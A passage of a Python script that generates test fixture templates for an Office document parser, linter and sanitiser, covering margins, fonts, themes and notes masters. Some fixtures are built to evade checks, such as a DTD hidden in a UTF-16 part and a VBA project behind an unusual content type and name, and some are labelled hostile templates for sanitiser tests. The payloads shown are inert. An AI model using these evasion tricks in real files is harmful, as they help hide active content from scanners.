    (inspect / "110-invalid-encrypted/template.docx").write_bytes(bytes.fromhex("D0CF11E0A1B11AE1") + b"\x00" * 504)
    # A DTD in a UTF-16 part, where a byte search for "<!DOCTYPE" finds nothing.
    hidden = '<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE x [<!ENTITY e "e">]><x>&e;</x>'
    docx(inspect / "111-invalid-utf16-dtd/template.docx", main_type="document",
         extra=[("customXml/item1.xml", "application/xml", b"\xff\xfe" + hidden.encode("utf-16-le"))])
    # A VBA project behind a lowercase content type and an unusual name.
    docx(inspect / "112-invalid-vba-content-type/template.docx", main_type="document",
         extra=[("word/project.bin", "application/vnd.ms-office.vbaproject", b"\x00" * 32)])
    # Masters and layouts listed many times over: each is read and reported once. Also a color slot
    # outside the twelve, and a placeholder type outside ST_PlaceholderType.
    pptx(inspect / "113-pptx-repeated-ids/template.pptx", repeat_ids=500, odd=True)
    # A body with more elements than a part's tree may have: the final section is still found. The
    # padding, which doesn't compress, keeps the package under 100:1. A zero page width is ignored.
    body = "<w:p/>" * 600_000 + '<w:sectPr><w:pgSz w:w="0" w:h="16838"/></w:sectPr>'
    seed, padding = 12345, bytearray()
    for _ in range(120_000):
        seed = (seed * 1103515245 + 12345) & 0x7FFFFFFF
        padding.append(seed >> 16 & 0xFF)
    docx(inspect / "114-docx-large-body/template.docx", main_type="document", document_body=body,
         extra=[("word/media/padding.bin", "application/octet-stream", bytes(padding))])
    # Page size and margins fall back separately, each element only when complete (§6.8, §10.5): a
    # Letter page is reported as given, and margins missing two sides give the defaults.
    docx(inspect / "115-docx-partial-page/template.docx", main_type="document",
         document_body='<w:sectPr><w:pgSz w:w="12240" w:h="15840"/><w:pgMar w:top="720" w:bottom="720"/></w:sectPr>')
    # A negative top margin is valid (Word doesn't move text for the header) and counts; margins
    # leaving no room for text on the page don't, and fall back whole (§6.8, §10.5).
    docx(inspect / "116-docx-negative-top-margin/template.docx", main_type="document",
         document_body='<w:sectPr><w:pgSz w:w="11906" w:h="16838"/>'
                       '<w:pgMar w:top="-1440" w:right="720" w:bottom="720" w:left="720" w:header="708" w:footer="708" w:gutter="0"/></w:sectPr>')
    docx(inspect / "117-docx-margins-exceed-page/template.docx", main_type="document",
         document_body='<w:sectPr><w:pgSz w:w="11906" w:h="16838"/>'
                       '<w:pgMar w:top="720" w:right="99999999" w:bottom="720" w:left="99999999" w:header="708" w:footer="708" w:gutter="0"/></w:sectPr>')

    # Supplied templates for lint and convert (§8.5, §10.4): a localized layout, bound by name or
    # by type, and house layouts the template lacks; then templates of the wrong kind, and one
    # without a theme or styles.
    pptx(root / "lint/139-pptx-template-binding/brand.potx", main_type="template")
    pptx(root / "render/119-pptx-supplied-template/brand.potx", main_type="template")
    docx(root / "lint/141-pptx-template-of-another-kind/brand.dotx")
    xltx(root / "lint/142-xlsx-workbook-template/brand.xltx")
    docx(root / "lint/143-docx-template-without-theme/brand.docx", styles=False, theme_part=False,
         document_body="", main_type="document")
    # Theme tokens for a workbook (§9.2): fonts any viewer has, and an accent white text doesn't read
    # on, so a striped table takes its dark header instead.
    pptx(root / "render/120-xlsx-theme-tokens/orange.potx", main_type="template",
         fonts=("Georgia", "Verdana"), accent1="C55A11")
    # Active and external content a deck mustn't carry over from its template (§10.4).
    pptx(root / "render/121-pptx-template-active-content/brand.potx", main_type="template",
         patch=active_content)
    # Sample slides of the template's own, which its master and a layout still jump to (§8.8).
    pptx(root / "render/122-pptx-template-slide-links/brand.potx", main_type="template",
         patch=template_slides)
    # A template without a notes master, for a deck with notes (§8.8).
    pptx(root / "render/123-pptx-notes-without-notes-master/brand.potx", main_type="template")
    pptx(root / "render/124-pptx-notes-master-4x3/brand.potx", main_type="template", patch=four_three_notes)
    # Fonts (§3, C62): a pptx template naming more families in the parts its output keeps, one pinned
    # to bytes that aren't a font; a docx embedding its fonts, one obfuscated; and a .potx made into
    # a pdf, which doesn't keep the embedding.
    fonts = root / "lint/144-pptx-fonts-unresolved"
    pptx(fonts / "brand.potx", main_type="template", patch=pptx_fonts)
    (fonts / "display.ttf").write_bytes(tiny_font())
    (fonts / "broken.ttf").write_bytes(b"This isn't a font.\n")
    docx(root / "lint/145-docx-embedded-fonts/brand.dotx", patch=docx_fonts)
    pptx(root / "lint/146-pdf-potx-fonts/brand.potx", main_type="template")
    # A pdf's fonts (§7.5, C68): theme fonts pinned in regular only, for a pdf and for docx; a font
    # whose embedding permissions forbid it in a pdf; and a template naming many families, of which
    # a pdf checks only the theme's, with its heading East Asian font mapping 東 and 京.
    for case in ["lint/154-pdf-font-style-unresolved", "lint/155-docx-font-style-unresolved"]:
        docx(root / case / "brand.dotx")
        (root / case / "tiny.ttf").write_bytes(tiny_font())
    restricted = root / "lint/156-pdf-font-restricted"
    pptx(restricted / "brand.potx", main_type="template")
    (restricted / "tiny.ttf").write_bytes(tiny_font())
    (restricted / "restricted.ttf").write_bytes(tiny_font(fs_type=2))
    resolved = root / "lint/157-pdf-theme-font-resolved"
    pptx(resolved / "brand.potx", main_type="template", patch=pptx_fonts)
    (resolved / "tiny.ttf").write_bytes(tiny_font())
    (resolved / "mincho.ttf").write_bytes(tiny_font("東京"))
    # A code run's East Asian face is the body's (§7.5): the body font pinned to a font mapping 東.
    code = root / "lint/158-pdf-code-east-asian"
    pptx(code / "brand.potx", main_type="template")
    (code / "tiny.ttf").write_bytes(tiny_font())
    (code / "sans.ttf").write_bytes(tiny_font("東"))
    # TOC entries are body text (§7.3, §7.5): lint/157's template, its heading font mapping 東京.
    toc = root / "lint/159-pdf-toc-entries"
    pptx(toc / "brand.potx", main_type="template", patch=pptx_fonts)
    (toc / "tiny.ttf").write_bytes(tiny_font())
    (toc / "mincho.ttf").write_bytes(tiny_font("東京"))
    # A notes master related by a type in another case (§8.8, §10.4).
    pptx(root / "render/125-pptx-notes-master-type-case/brand.potx", main_type="template", patch=odd_notes_master)
    # Hostile docx templates (§10.4, C70), read by compyla-ooxml's sanitiser tests until a docx
    # render fixture uses them (#108).
    docx(root / "templates/docx-active-content.dotx", document_body=ACTIVE_BODY, patch=docx_active_content)
    docx(root / "templates/docx-unbalanced-fields.dotx", document_body=UNBALANCED_BODY, patch=docx_unbalanced_fields)


if __name__ == "__main__":
    main()
